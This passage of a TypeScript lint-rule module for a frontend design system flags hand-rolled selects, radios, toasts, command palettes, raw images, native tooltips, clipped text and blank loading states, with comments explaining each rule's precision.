const LISTBOX_MITIGATED = /@enigmax\/primitives|createSelect|useSelectContext|<Select|SelectRoot|radix-ui|@headlessui|downshift|react-select|@mui\/material|antd|@mantine|@chakra-ui|primereact|enigma:allow-hand-rolled-select/;

export function handRolledSelect(content: string): { line: number; detail: string; }[] {
    if (LISTBOX_MITIGATED.test(content)) return [];
    if (!LISTBOX_ROLE.test(content) || !LISTBOX_OPEN.test(content) || !LISTBOX_OPTIONS.test(content)) return [];
    const lines = content.split("\n");
    for (let i = 0; i < lines.length; i++) {
        const line = lines[i]!;
        if (COMMENT_LINE.test(line) || /enigma:/.test(line)) continue;
        if (!LISTBOX_ROLE.test(line)) continue;
        return [{ line: i + 1, detail: "a listbox role over an options list with its own open state" }];
    }
    return [];
}

/**
 * The NATIVE select, in a project that already ships a better one.
 *
 * `fe-select-hand-rolled` above is the other half of this and deliberately lets the native
 * element through: `<select>` needs no role, and replacing it badly is worse than using it.
 * What that leaves uncovered is the case this rule exists for - reaching for the native one
 * in a codebase where the primitive is RIGHT THERE, which is how a filter with 36 options
 * ends up as an OS-drawn popup that cannot show an icon, cannot be searched, and is styled
 * by nothing the design system owns.
 *
 * The trigger is the primitive's own presence in the same file, which is what keeps this
 * from firing across the world's forms: a project without `@enigmax/primitives` can never
 * match, by construction. A mapped options list is required with it, because a native select
 * over two or three literal `<option>`s is a fine control and not what this is about.
 */
// CASE-SENSITIVE, and that is the whole precision of this rule rather than a detail: a JSX
// component is capitalised and an HTML element is not, so `/<select/i` also matches `<Select>`
// - the primitive itself. Measured over 6385 files before the flag came off, all three
// findings were `<Select>` call sites, including the one component written to answer this very
// rule. A rule that blocks its own answer is worse than no rule.
const NATIVE_SELECT = /<select\b/;
const NATIVE_SELECT_MAPPED = /<option\b|\.map\(/;
const NATIVE_SELECT_TRIGGER = /@enigmax\/primitives/;
const NATIVE_SELECT_MITIGATED = /enigma:allow-native-select|SelectRoot|useSelectContext/;

export function nativeSelectOverPrimitive(content: string): { line: number; detail: string; }[] {
    if (NATIVE_SELECT_MITIGATED.test(content)) return [];
    if (!NATIVE_SELECT_TRIGGER.test(content) || !NATIVE_SELECT.test(content) || !NATIVE_SELECT_MAPPED.test(content)) return [];
    const lines = content.split("\n");
    for (let i = 0; i < lines.length; i++) {
        const line = lines[i]!;
        if (COMMENT_LINE.test(line) || /enigma:/.test(line)) continue;
        if (!NATIVE_SELECT.test(line)) continue;
        return [{ line: i + 1, detail: "a native <select> in a file that already imports the primitives package" }];
    }
    return [];
}

/**
 * A radio group built by hand, in either of its two forms.
 *
 * The CUSTOM one is a `role="radio"` element carrying its own `aria-checked`: every behaviour
 * the native input gave for free has to be rebuilt, and the arrow keys that move and select,
 * the single Tab stop, the skipped disabled item and the value a form posts are the parts
 * that never are. That form is flagged anywhere a radio library is not in the file.
 *
 * The NATIVE one is fine on its own - it is what the primitive renders - and only becomes a
 * finding where the project already ships `RadioGroup`: there a bare `type="radio"` is the
 * operating system's dot beside a designed control, with the label, description and error
 * wiring written again by hand. "Ships it" is the import in the file or a runtime dependency
 * on @enigmax/primitives, so a project without the package can never match this half.
 */
const CUSTOM_RADIO = /role=["'{\s]*["']?radio["']/;
const CUSTOM_RADIO_STATE = /aria-checked/;
const NATIVE_RADIO = /type=["'{\s]*["']?radio["']|type:\s*["']radio["']/;
const RADIO_MITIGATED = /RadioGroupRoot|useRadioGroupContext|<RadioGroup\b|radix-ui|@radix-ui|@headlessui|react-aria|@ariakit|@mui\/material|antd|@mantine|@chakra-ui|primereact|enigma:allow-hand-rolled-radio/;
const primitivesDependencyCache = new Map<string, boolean>();

/** Whether the project at `root` lists @enigmax/primitives as a runtime dependency. */
function dependsOnPrimitives(root: string): boolean {
    const cached = primitivesDependencyCache.get(root);
    if (cached !== undefined) return cached;
    let found = false;
    try { found = "@enigmax/primitives" in (JSON.parse(readFileSync(join(root, "package.json"), "utf8")).dependencies ?? {}); } catch { /* no manifest: no signal */ }
    primitivesDependencyCache.set(root, found);
    return found;
}

export function handRolledRadio(content: string, file: string): LineHit[] {
    if (RADIO_MITIGATED.test(content)) return [];
    const custom = CUSTOM_RADIO.test(content) && CUSTOM_RADIO_STATE.test(content);
    const native = !custom && NATIVE_RADIO.test(content) && (/@enigmax\/primitives/.test(content) || (() => {
        const root = findProjectRoot(file);
        return root ? dependsOnPrimitives(root) : false;
    })());
    if (!custom && !native) return [];
    const pattern = custom ? CUSTOM_RADIO : NATIVE_RADIO;
    const lines = content.split("\n");
    for (let i = 0; i < lines.length; i++) {
        const line = lines[i]!;
        if (COMMENT_LINE.test(line) || /enigma:/.test(line) || !pattern.test(line)) continue;
        return [{
            line: i + 1,
            detail: custom
                ? "a role=\"radio\" element with its own aria-checked"
                : "a native radio in a project that already ships RadioGroup from @enigmax/primitives"
        }];
    }
    return [];
}

/**
 * A raw `<img>` in a project that already has an image component. One component for every content
 * image is what makes loading, sizing, alt text, lazy decoding and a lightbox consistent; an `<img>`
 * per page is the duplication a professional codebase does not carry, and the defect users reported
 * having to point out every time.
 *
 * "Has one" is decided from the project, never guessed: `@enigmax/primitives` (enigma's `Image`),
 * the framework's own (`next/image`, `astro:assets`, `@nuxt/image`), or a component of the
 * project's named `Image` in a usual components folder. Without any of those the rule says nothing.
 * CASE-SENSITIVE `<img`, so `<Image>` - the answer - never matches, and the component's own file
 * (it has to render an `<img>` somewhere) is exempt by name and by definition.
 */
const RAW_IMG = /<img\b/;
const ALLOW_RAW_IMG = /enigma:allow-raw-img/;
// Decoration, not content: an empty alt, an SVG, or a logo/icon/flag source. Those stay raw.
const DECORATIVE_IMG = /alt=(?:""|''|\{["']{2}\})|\.svg\b|\b(?:logo|icon|flag|favicon|sprite)/i;
const IMAGE_COMPONENT_FILE = /(?:^|\/)(?:image|img|picture)\.(?:tsx|jsx|vue|svelte|astro)$/i;
const DEFINES_IMAGE = /\b(?:function|const|class)\s+(?:Image|Img|Picture)\b/;
const LOCAL_IMAGE_COMPONENTS = ["src/components", "components", "src/components/ui", "components/ui", "src/lib/components", "app/components"];
const imageComponentCache = new Map<string, string | null>();

/** The image component the project at `root` already has, named for the message, or null. */
function projectImageComponent(root: string): string | null {
    const cached = imageComponentCache.get(root);
    if (cached !== undefined) return cached;
    // Runtime dependencies only: a library that lists the framework as a peer or dev dependency
    // is the one IMPLEMENTING components, not an app that should be using one.
    let deps: Record<string, string> = {};
    try { deps = JSON.parse(readFileSync(join(root, "package.json"), "utf8")).dependencies ?? {}; } catch { /* no manifest: no signal */ }
    let found: string | null = null;
    if ("@enigmax/primitives" in deps) found = "`Image` from @enigmax/primitives (`enigma add image`)";
    else if ("next" in deps) found = "`Image` from next/image";
    else if ("astro" in deps) found = "`Image` from astro:assets";
    else if ("@nuxt/image" in deps) found = "`NuxtImg` from @nuxt/image";
    else {
        for (const dir of LOCAL_IMAGE_COMPONENTS) {
            let names: string[] = [];
            try { names = readdirSync(join(root, dir)); } catch { continue; }
            const hit = names.find((n) => /^(?:image|img|picture)\.(?:tsx|jsx|vue|svelte|astro)$/i.test(n));
            if (hit) { found = `the project's own \`${dir}/${hit}\``; break; }
        }
    }
    imageComponentCache.set(root, found);
    return found;
}

/** The `<img` element starting on line `start`, through its closing `>` (bounded), joined into one string. */
function imgElementAt(lines: string[], start: number): string {
    const parts: string[] = [];
    for (let i = start; i < lines.length && i < start + 30; i++) {
        const text = i === start ? lines[i]!.slice(lines[i]!.search(RAW_IMG)) : lines[i]!;
        parts.push(text);
        if (/(?<!=)>/.test(text)) break;
    }
    return parts.join("\n");
}

export function rawImgOverComponent(content: string, file: string): LineHit[] {
    const norm = file.replace(/\\/g, "/");
    if (!RAW_IMG.test(content) || IMAGE_COMPONENT_FILE.test(norm) || DEFINES_IMAGE.test(content)) return [];
    const root = findProjectRoot(file);
    const component = root ? projectImageComponent(root) : null;
    if (!component) return [];
    const lines = content.split("\n");
    const hits: LineHit[] = [];
    for (let i = 0; i < lines.length; i++) {
        const line = lines[i]!;
        if (!RAW_IMG.test(line) || COMMENT_LINE.test(line) || allowedAt(lines, i, ALLOW_RAW_IMG)) continue;
        const element = imgElementAt(lines, i);
        if (DECORATIVE_IMG.test(element) || ALLOW_RAW_IMG.test(element)) continue;
        hits.push({ line: i + 1, detail: `this project already has ${component}` });
    }
    return hits;
}

/**
 * A `title` attribute in a project that draws every title as the browser's native tooltip.
 *
 * The native box cannot be styled, themed, positioned or delayed, shows nothing on keyboard focus,
 * and is the "ugly rectangle" users keep reporting. The fix is NOT to stop writing `title` - the
 * frontend policy asks for it on every icon action - but to mount the tooltip layer once
 * (`createTooltips()` / `<Tooltips />` from @enigmax/primitives), after which every title renders
 * styled. So the rule is decided by the PROJECT: once anything in it mounts the layer, or carries
 * the `enigma:tooltip-layer` marker for a layer of its own, no title anywhere is a finding.
 *
 * Only an attribute on a lowercase element counts: `<Card title="...">` is a component prop, and
 * `<iframe title>` names a frame rather than drawing a tooltip. An empty title (`title=""`, the
 * native way to silence an ancestor's) is not a tooltip either.
 */
const TITLE_ATTRIBUTE = /(?<=\s)(?:(?:v-bind)?:title|\[title\]|title)=(?!""|''|\{["']{2}\})/g;
const NOT_TOOLTIP_TAGS = new Set(["iframe", "frame", "link", "style", "meta", "html", "head", "body", "title"]);
const TOOLTIP_LAYER = /\bcreateTooltips\s*\(|<Tooltips\b|enigma:tooltip-layer/;
const ALLOW_NATIVE_TITLE = /enigma:allow-native-title/;
const tooltipLayerCache = new Map<string, boolean>();
const LAYER_SCAN_EXT = /\.(?:[cm]?[jt]sx?|vue|svelte|astro|html)$/;
const LAYER_SCAN_SKIP = new Set(["node_modules", "dist", "build", "out", "coverage", "vendor", ".next", ".astro", ".svelte-kit", ".nuxt", ".output"]);

/**
 * Whether anything in the repository or workspace holding `root` mounts the tooltip layer. A shared
 * package (`packages/ui`) is mounted by the app beside it, so the whole tree is searched, not the
 * nearest package. `git grep` over the work tree first (fast, honours ignores), then a bounded walk.
 */
function projectMountsTooltips(root: string): boolean {
    const cached = tooltipLayerCache.get(root);
    if (cached !== undefined) return cached;
    let found = false;
    try {
        const out = execFileSync("git", ["grep", "-l", "--untracked", "-E", "createTooltips[[:space:]]*\\(|<Tooltips\\b|enigma:tooltip-layer", "--", ":/"], { cwd: root, encoding: "utf8", stdio: ["ignore", "pipe", "ignore"], timeout: 5000 });
        found = out.trim().length > 0;
    } catch (error) {
        // git grep exits 1 for "no match"; anything else (not a repository, no git) walks instead.
        const status = (error as { status?: number; }).status;
        if (status !== 1) found = walkForTooltipLayer(workspaceRoot(root));
    }
    tooltipLayerCache.set(root, found);
    return found;
}

/** The workspace `root` belongs to: the nearest ancestor declaring workspaces, else `root` itself. */
function workspaceRoot(root: string): string {
    let dir = root;
    for (let i = 0; i < 40; i++) {
        if (existsSync(join(dir, "pnpm-workspace.yaml"))) return dir;
        try { if (JSON.parse(readFileSync(join(dir, "package.json"), "utf8")).workspaces) return dir; } catch { /* none */ }
        const parent = dirname(dir);
        if (parent === dir) break;
        dir = parent;
    }
    return root;
}

function walkForTooltipLayer(root: string): boolean {
    const pending = [root];
    let budget = 4000;
    while (pending.length && budget > 0) {
        const dir = pending.pop()!;
        let names: string[] = [];
        try { names = readdirSync(dir); } catch { continue; }
        for (const name of names) {
            if (name.startsWith(".") || LAYER_SCAN_SKIP.has(name)) continue;
            const path = join(dir, name);
            let stats;
            try { stats = statSync(path); } catch { continue; }
            if (stats.isDirectory()) { pending.push(path); continue; }
            if (!LAYER_SCAN_EXT.test(name) || stats.size > 512 * 1024 || --budget < 0) continue;
            try { if (TOOLTIP_LAYER.test(readFileSync(path, "utf8"))) return true; } catch { /* unreadable: not it */ }
        }
    }
    return false;
}

/** The element a `title=` at `index` belongs to, or null when it is not inside an opening tag. */
function tagAround(content: string, index: number): string | null {
    const start = content.lastIndexOf("<", index);
    if (start === -1) return null;
    const between = content.slice(start, index);
    // A `>` that is not part of an arrow (`=>`) or a comparison inside braces closed the tag.
    if (/(?<![=-])>/.test(between.replace(/\{[^{}]*\}/g, ""))) return null;
    return /^<([a-zA-Z][\w.:-]*)/.exec(between)?.[1] ?? null;
}

export function nativeTitleTooltip(content: string, file: string): LineHit[] {
    if (!/title\]?=/.test(content) || TOOLTIP_LAYER.test(content)) return [];
    const candidates: number[] = [];
    for (const match of content.matchAll(TITLE_ATTRIBUTE)) {
        const tag = tagAround(content, match.index!);
        // Lowercase first letter and no dot: an HTML or custom element, not a component.
        if (!tag || !/^[a-z]/.test(tag) || tag.includes(".") || NOT_TOOLTIP_TAGS.has(tag)) continue;
        candidates.push(match.index!);
    }
    if (!candidates.length) return [];
    const root = findProjectRoot(file);
    if (root && projectMountsTooltips(root)) return [];
    const lines = content.split("\n");
    const hits: LineHit[] = [];
    const seen = new Set<number>();
    for (const index of candidates) {
        const line = content.slice(0, index).split("\n").length - 1;
        if (seen.has(line) || COMMENT_LINE.test(lines[line]!) || allowedAt(lines, line, ALLOW_NATIVE_TITLE)) continue;
        seen.add(line);
        hits.push({ line: line + 1, detail: `<${tagAround(content, index)} title> draws the browser's native tooltip; nothing in this project mounts the tooltip layer` });
    }
    return hits;
}

/**
 * A toast stack built by hand: a queue of messages and a timer that removes them.
 *
 * Two parts, not three, because together they are already unambiguous - an array named for
 * toasts plus a `setTimeout` is a toast stack and nothing else. What it is missing is the part
 * nobody writes on the first pass: a timer that pauses on hover and on a hidden tab, one that
 * survives a re-render without restarting, a stack that does not push the page around as it
 * grows, and an announcement a screen reader actually hears.
 */
const TOAST_QUEUE = /\bset(?:Toasts?|Snackbars?)\b|\btoasts\.(?:map|filter|slice)\b|\btoastQueue\b/;
const TOAST_TIMER = /setTimeout\(/;
/**
 * `ToastT` and `ToasterProps` are in there so the rule never flags the implementation it points
 * at: the primitive's own `react/toast/index.tsx` is a queue of toasts on a timer, which is
 * exactly the signature. A rule that blocks its own answer is worse than no rule.
 */
const TOAST_MITIGATED = /@enigmax\/primitives|createNotifications|useNotifications|<Toaster|ToastT\b|ToasterProps\b|["']sonner["']|react-hot-toast|react-toastify|notistack|@radix-ui|@mui\/material|@chakra-ui|@mantine|antd|enigma:allow-hand-rolled-toast/;

export function handRolledToast(content: string): { line: number; detail: string; }[] {
    if (TOAST_MITIGATED.test(content)) return [];
    if (!TOAST_QUEUE.test(content) || !TOAST_TIMER.test(content)) return [];
    const lines = content.split("\n");
    for (let i = 0; i < lines.length; i++) {
        const line = lines[i]!;
        if (COMMENT_LINE.test(line) || /enigma:/.test(line)) continue;
        if (!TOAST_QUEUE.test(line)) continue;
        return [{ line: i + 1, detail: "a queue of toasts dismissed by a timer" }];
    }
    return [];
}

/**
 * A command palette built by hand: Ctrl/Cmd+K, an open panel, and a filtered list.
 *
 * The shortcut alone is not enough - Cmd+K that focuses a search field is a shortcut, not a
 * palette - so the panel and the filter have to be there too. The defects are the ones the
 * palette primitive lists: a highlight that sits past the end of a shortened list so Enter opens
 * nothing, arrow keys that stop at the last row instead of wrapping, focus that leaves the field
 * so a screen reader hears nothing move, and a query that is still there when it reopens.
 */
const PALETTE_SHORTCUT = /key\s*===?\s*["'`][kK]["'`]/;
const PALETTE_MODIFIER = /metaKey|ctrlKey/;
const PALETTE_OPEN = /\bset(?:Open|IsOpen|PaletteOpen|CommandOpen|Palette)\b/;
const PALETTE_FILTER = /\bquery\b|\bfilter\(|\bsearch\b/i;
const PALETTE_MITIGATED = /@enigmax\/primitives|isPaletteShortcut|usePaletteContext|<SearchPalette|PaletteRoot|["']cmdk["']|\bkbar\b|enigma:allow-hand-rolled-palette/;

export function handRolledPalette(content: string): { line: number; detail: string; }[] {
    if (PALETTE_MITIGATED.test(content)) return [];
    if (!PALETTE_SHORTCUT.test(content) || !PALETTE_MODIFIER.test(content)) return [];
    if (!PALETTE_OPEN.test(content) || !PALETTE_FILTER.test(content)) return [];
    const lines = content.split("\n");
    for (let i = 0; i < lines.length; i++) {
        const line = lines[i]!;
        if (COMMENT_LINE.test(line) || /enigma:/.test(line)) continue;
        if (!PALETTE_SHORTCUT.test(line)) continue;
        return [{ line: i + 1, detail: "Ctrl/Cmd+K opening a filtered panel" }];
    }
    return [];
}

/**

 * Single-line clipping, in the dialects a project writes it in. `line-clamp` is deliberately NOT
 * here: a two-line clamp is body copy, and a tooltip on a paragraph is not the convention.
 */
const CLIP_ONE_LINE = /\btruncate\b|\btext-ellipsis\b|text-overflow\s*:\s*ellipsis/;

/**
 * A JSX/template child that is an expression: the element renders a value, not fixed copy.
 *
 * The `>` must CLOSE A TAG, which is what the lookbehind is for. Without it the pattern also
 * matched an arrow function's `=> {`, so any line holding the identifier `truncate` next to a
 * callback body - `const truncate = (s, n) => { ... }`, `useMemo(() => { ... truncate ... })` -
 * became a block finding on code that clips nothing, and the fixer correctly declined it, leaving
 * the turn denied with no exit but a marker. The excluded characters are every operator that ends
 * in `>`: `=>`, `<=`, `>=`, `!=`, `-->`, `>>`.
 *
 * And the brace must open a VALUE. SVELTE - and only Svelte - spells control flow in the same
 * braces (`{#if}`, `{#each}`, `{/if}`, `{:else}`, `{@html}`); Astro is named alongside it in most
 * accounts of this, wrongly, since its template is JSX-expression based (`{cond && <p/>}`,
 * `{list.map(...)}`) and its control features are attribute directives (`set:html`, `client:load`,
 * `is:raw`). The rule matches `.svelte` while the fixer declines every file that is not
 * `.jsx`/`.tsx`, so a block opener read as a rendered value was the arrow-function false positive
 * again, one dialect over: a denied turn with no repair available. `/` is the one sigil that is not
 * Svelte-only - it also opens a JSX COMMENT child (`>{/*`), which is no more a value than a control
 * block is. The sigils are excluded rather than the constructs, because a sigil is never the first
 * character of an expression.
 */
const DYNAMIC_CHILD = /(?<![=!<>-])>\s*\{(?![#/:@])/;

/** Any way the full value stays reachable: the native tooltip, an accessible name, or a tooltip component. */
const VALUE_REACHABLE = /\btitle\s*=|aria-label\s*=|<\s*Tooltip|TooltipTrigger|data-tooltip|hoverCard|HoverCard/i;

/** How far above the clipping line a wrapper may carry the tooltip. */
const WRAPPER_LOOKBACK = 4;

/** The marker, scoped to the clipping element's own block rather than to the file (the fe-server-first precedent). */
const ALLOW_CLIPPED_VALUE = /enigma:allow-clipped-value/;

/**
 * Values clipped to an ellipsis with the full string reachable nowhere.
 *
 * This is the one slice of variable-length text with a file-local signature, and text-overflow.md
 * records why the rest has none: the layout defect ("the name pushes the card open", "the button is
 * squashed") is a RELATION between an ancestor's overflow and a child's, so a rule written for it
 * flags correct markup - one was, and it was deleted after a browser measurement. Clipping is
 * different. The element that clips is the element that hides the value, so whether the user can
 * still read it is decided by that element and the wrapper immediately above it.
 *
 * THE CORPUS MEASUREMENT LIVES IN text-overflow.md AND IS DELIBERATELY NOT RESTATED HERE - not the
 * composition, the two widths and their per-extension splits, the findings, the fixer's share, nor
 * the sigil differential. Keeping three prose copies of one figure set in agreement is what let two
 * of them drift, so the note is the one place a number is added or corrected. What a reader of this
 * code needs from it is the ORDER OF MAGNITUDE: 88% of the corpus lines that clip a dynamic value
 * hide it with the full string reachable nowhere. That is the DEFAULT in real code rather than an
 * occasional slip, which is what puts the rule at the diff stage - an edit-stage rule would report
 * a project's existing rows on any unrelated edit to their files, forever - and what makes the
 * FIXER rather than the message the thing that pays for it, since it repairs four in five of them
 * with no message, no turn and no tokens.
 *
 * TWO WARNINGS ABOUT MEASURING IT, both paid for here. (1) A corpus scan measures VOLUME and cannot
 * validate correctness: BOTH false positives above removed zero corpus findings, and both had to be
 * found by PROBING - so a corpus count can never be the thing that clears a pattern change. (2)
 * NEVER MIX THE TWO WIDTHS. CLIP_ONE_LINE also matches the identifier `truncate`, its call sites,
 * static copy and CSS, none of which render a value, so both halves of that 88% have to be measured
 * through DYNAMIC_CHILD - counting the denominator at the wider width understates it to 43%. Every
 * figure in the note comes from ONE run over ONE file set and states the width it was taken at.
 */
export function truncatedValueUnreachable(content: string): { line: number; detail: string; }[] {
    const lines = content.split("\n");
    const out: { line: number; detail: string; }[] = [];
    for (let i = 0; i < lines.length; i++) {
        const line = lines[i]!;
        if (COMMENT_LINE.test(line) || /enigma:/.test(line)) continue;
        if (!CLIP_ONE_LINE.test(line) || !DYNAMIC_CHILD.test(line)) continue;
        if (VALUE_REACHABLE.test(line)) continue;
        // A Tooltip or a titled wrapper routinely sits a few lines above the element it describes.
        if (lines.slice(Math.max(0, i - WRAPPER_LOOKBACK), i).some((l) => VALUE_REACHABLE.test(l))) continue;
        // Scoped, like the two sibling rules. The flagged line is a JSX/template CHILD, where a
        // trailing `//` comment renders as visible text - so same-line-only left this rule's single
        // exit almost unwritable.
        if (markedNearby(lines, i, ALLOW_CLIPPED_VALUE)) continue;
        out.push({ line: i + 1, detail: "the value is ellipsised here and its full text is carried by nothing on this element or its wrapper" });
    }
    return out;
}

/**
 * A lowercase DOM element whose ENTIRE child is one member expression - the shape the fixer can
 * copy into a `title`. Group 1 is the tag, reused as a backreference so the closing tag must match.
 */
const CLIPPED_SIMPLE_VALUE = /<([a-z][a-z0-9]*)\b([^<>]*)>\s*\{\s*([A-Za-z_$][\w$]*(?:\??\.[\w$]+)*)\s*\}\s*<\/\1>/;

/**
 * Bindings whose value is not text: `title={children}` renders [object Object]. The dotted branch
 * carries the same names as the bare one - `{row.content}` is a ReactNode for exactly the reason
 * `{content}` is, and a title written from it is worse than the finding it cleared.
 */
const NOT_TEXT_BINDING = /^(children|icon|node|element|content|component)$|\.(children|icon|node|element|content|component)$/i;

/** An async server route component: the function whose await the router waits on. */
const ASYNC_ROUTE = /export\s+default\s+async\s+function\b/;

/**
 * A DYNAMIC read awaited in that component. Restricted to database and ORM calls on purpose: an
 * awaited `fetch` is as often a build-time CMS or docs read, where there is no runtime wait to
 * hide, and including it was what made the earlier attempt at this rule imprecise.
 */
const SERVER_DATA_AWAIT = /await\s+(prisma|db|supabase|drizzle|knex|mongoose)\b|await\s+[\w.]{1,40}\.(findMany|findUnique|findFirst|aggregate|groupBy|count|createQueryBuilder)\s*\(/;

/** A streaming boundary declared in the file itself. */
const STREAM_BOUNDARY = /<\s*Suspense\b/;

/** The marker, scoped to the awaiting block rather than to the file (the fe-server-first precedent). */
const ALLOW_BLOCKING_PAGE = /enigma:allow-blocking-page/;

/** A route's own `loading.tsx`, in every extension Next accepts for it. */
const LOADING_BOUNDARY_FILE = /^loading\.(jsx?|tsx)$/;

/**
 * Async route components that await their data with no streaming boundary anywhere above them.
 *
 * The boundary is a property of the SEGMENT, not of the file: Next applies the nearest `loading.tsx`
 * at or above the route, so the check walks up to the app directory before reporting. That walk is
 * load-bearing - 7 of the 11 measured candidates are covered by an ancestor `loading.tsx` and a
 * sibling-only test would have reported every one of them. It is also the only DISK read in the
 * engine, so it runs last, once the content has already produced a finding: a route with no awaited
 * query pays nothing for it.
 *
 * Every awaited query is reported, not just the first. The turn-end sweep keeps only findings
 * anchored to a line the change ADDED, so a single anchor on a pre-existing await made the rule
 * silent on exactly the case it is for - a route that gains a second blocking query.
 */
export function pageAwaitWithoutBoundary(content: string, file: string): { line: number; detail: string; }[] {
    if (/^\s*["']use client["']/m.test(content)) return [];
    if (!ASYNC_ROUTE.test(content)) return [];
    const lines = content.split("\n");
    // A COMMENTED-OUT <Suspense> is not a boundary, and clearing the rule on one would let the
    // finding be dismissed by pasting the fix into a comment.
    if (lines.some((l) => !COMMENT_LINE.test(l) && STREAM_BOUNDARY.test(l))) return [];
    const out: { line: number; detail: string; }[] = [];
    for (let i = 0; i < lines.length; i++) {
        const line = lines[i]!;
        if (COMMENT_LINE.test(line) || /enigma:/.test(line) || !SERVER_DATA_AWAIT.test(line)) continue;
        if (markedNearby(lines, i, ALLOW_BLOCKING_PAGE)) continue;
        out.push({ line: i + 1, detail: "the route awaits this query before it returns any markup, and neither a loading.tsx in the segment chain nor a <Suspense> boundary lets the shell paint first" });
    }
    if (!out.length || nearestLoadingBoundary(file)) return [];
    return out;
}

/** A component loaded on demand: React.lazy, next/dynamic, loadable, or a dynamic import(). */
const LAZY_LOAD = /\blazy\s*\(|\bdynamic\s*\(|\bloadable\s*\(|\bimport\s*\(/;

/** A lazy boundary or dynamic() option that draws nothing while the chunk downloads. */
const BLANK_LAZY_FALLBACK = /\bfallback\s*=\s*\{\s*(null|undefined|<\s*>\s*<\s*\/\s*>|""|'')\s*\}|\bloading\s*:\s*\(\s*\)\s*=>\s*(null|undefined|<\s*>\s*<\s*\/\s*>)\s*(?:[,}]|$)/;

const ALLOW_BLANK_FALLBACK = /enigma:allow-blank-fallback/;

/** What a screen-level lazy boundary wraps: a page, view, route, outlet or a bundle of screens. */
// `View` is deliberately absent: editor node views and embedded widgets (`CodeBlockView`) carry it.
// MEASURED over 330178 non-test source files: 10 hits, the route-level ones in a large CRM's router
// and one decorative background page (the marker's case).
const LAZY_SCREEN = /<\s*[\w.]*(Page|Screen|Route|Routes|Outlet|Bundle|Module)\b|\bloading\s*:/;

/**
 * Lazy-loaded screens that render nothing while their code downloads.
 *
 * Two shapes. The declared one: a `fallback={null}` / `loading: () => null` in a file that loads
 * code on demand. The hand-rolled one: a state slot filled from `import()` (`setModule` within a few
 * lines after the import) and then guarded with `if (!Module) return null` - the shape of a custom
 * "mount" component that waits for a whole bundle. Tying the guard to the state the import fills is
 * what keeps `if (!user) return null` in the same file out of it.
 */
export function lazyBlankFallback(content: string): { line: number; detail: string; }[] {
    if (!LAZY_LOAD.test(content)) return [];
    const lines = content.split("\n");
    const out: { line: number; detail: string; }[] = [];
    const filled = new Set<string>();
    for (let i = 0; i < lines.length; i++) {
        if (COMMENT_LINE.test(lines[i]!) || !/\bimport\s*\(/.test(lines[i]!)) continue;
        for (const line of lines.slice(i, i + 5)) {
            for (const m of line.matchAll(/\bset([A-Z][\w$]*)\s*\(/g)) filled.add(m[1]!);
        }
    }
    for (let i = 0; i < lines.length; i++) {
        const line = lines[i]!;
        if (COMMENT_LINE.test(line) || /enigma:/.test(line) || markedNearby(lines, i, ALLOW_BLANK_FALLBACK)) continue;
        // Only a SCREEN behind the boundary: the measured corpus (118 hits in mature apps) was almost
        // all lazy dialogs, context menus and background services, where drawing nothing until the
        // code lands is correct. The boundary itself or the element it wraps (next 3 lines) has to
        // name a page, a route or a bundle of them.
        if (BLANK_LAZY_FALLBACK.test(line) && LAZY_SCREEN.test(lines.slice(i, i + 4).join("\n"))) {
            out.push({ line: i + 1, detail: "the lazy boundary's fallback is empty, so the screen is blank until its code downloads" });
            continue;
        }
        const guard = /\bif\s*\(\s*!\s*([A-Za-z_$][\w$]*)\s*\)\s*return\s+(null|undefined|<\s*>\s*<\s*\/\s*>)/.exec(line);
        if (!guard) continue;
        const name = guard[1]!;
        if (filled.has(name[0]!.toUpperCase() + name.slice(1))) {
            out.push({ line: i + 1, detail: `\`${name}\` is filled by a dynamic import, and the component renders nothing until it arrives` });
        }
    }
    return out;
}

/** A route's own loading frame (Next.js app router `loading.tsx`). */
const ROUTE_LOADING_FILE = /(?:^|[\\/])loading\.(?:tsx|jsx)$/;

/** A placeholder named for a whole screen. `View` is out for the reason LAZY_SCREEN gives. */
const SCREEN_PLACEHOLDER_DECL = /^\s*(?:export\s+)?(?:default\s+)?(?:function\s+|const\s+)(\w*(?:Page|Screen|Route)(?:Skeleton|Loading|Loader|Placeholder|Fallback))\b/;

/** A grey stand-in: a skeleton/shimmer/placeholder element or a pulsing block. */
const PLACEHOLDER_ELEMENT = /<\s*\w*(?:Skeleton|Shimmer|Placeholder)\b|animate-pulse/;

/** Copy drawn as itself: translated text, or a literal title/label handed to a component. */
const STATIC_COPY = /\{\s*(?:t|i18n\._|intl\.formatMessage|formatMessage)\s*\(|<\s*Trans\b|\b(?:title|heading|label|description)\s*=\s*(?:"[^"]+"|'[^']+'|\{\s*(?:t|i18n\._)\s*\()/;

/** The page's own chrome reused in the frame: `<DownloadsHeader />`, `<SettingsTabs />`. */
const COPY_COMPONENT = /<\s*[A-Z]\w*(?:Header|Heading|Title|Toolbar|Tabs|Breadcrumbs?)\b[^<>]*\/>/;

/** A literal text node in any script, on one line or alone between its tags. */
const LITERAL_TEXT = />\s*\p{Lu}[\p{L}\p{N} ,.'&:%/()!?-]{2,60}\s*</u;
const LITERAL_TEXT_LINE = /^\s*\p{Lu}[\p{L}\p{N} ,.'&:%/()!?-]{2,60}\s*$/u;

const ALLOW_STATIC_SKELETON = /enigma:allow-static-skeleton/;

/**
 * A screen's loading frame that draws every piece of it as a grey bar, the page title included.
 *
 * The scope rules (fe-view-blanked-while-loading, fe-lazy-blank-fallback) all pass on this shape,
 * because it IS a placeholder shaped like the page: a `loading.tsx` or a `*PageSkeleton` with a bar
 * where "Settings" goes, bars where the field labels go and bars where the buttons go. All of that
 * copy is known before any request, so the frame should draw it as itself and grey out only the
 * values. The signal is file-local and exact: a screen-level placeholder whose body holds a
 * placeholder element and no heading, no literal text node and no translated or prop-passed copy.
 * MEASURED over 18545 distinct non-test UI files: 19 hits (loading files and `*PageSkeleton` components),
 * every one a static title or label drawn as a bar.
 */
export function staticCopySkeletoned(content: string, file: string): { line: number; detail: string; }[] {
    if (!PLACEHOLDER_ELEMENT.test(content)) return [];
    const lines = content.split("\n");
    const anchors: number[] = [];
    if (ROUTE_LOADING_FILE.test(file)) {
        let main = lines.findIndex((line) => /\bexport\s+default\b/.test(line) && !COMMENT_LINE.test(line));
        // `export default Loading;` at the bottom: anchor on the declaration it names instead.
        const named = main >= 0 ? /\bexport\s+default\s+([A-Za-z_$][\w$]*)\s*;?\s*$/.exec(lines[main]!) : null;
        if (named) main = lines.findIndex((line) => new RegExp(`^\\s*(?:function\\s+|const\\s+)${named[1]}\\b`).test(line));
        if (main >= 0) anchors.push(main);
    }
    lines.forEach((line, i) => {
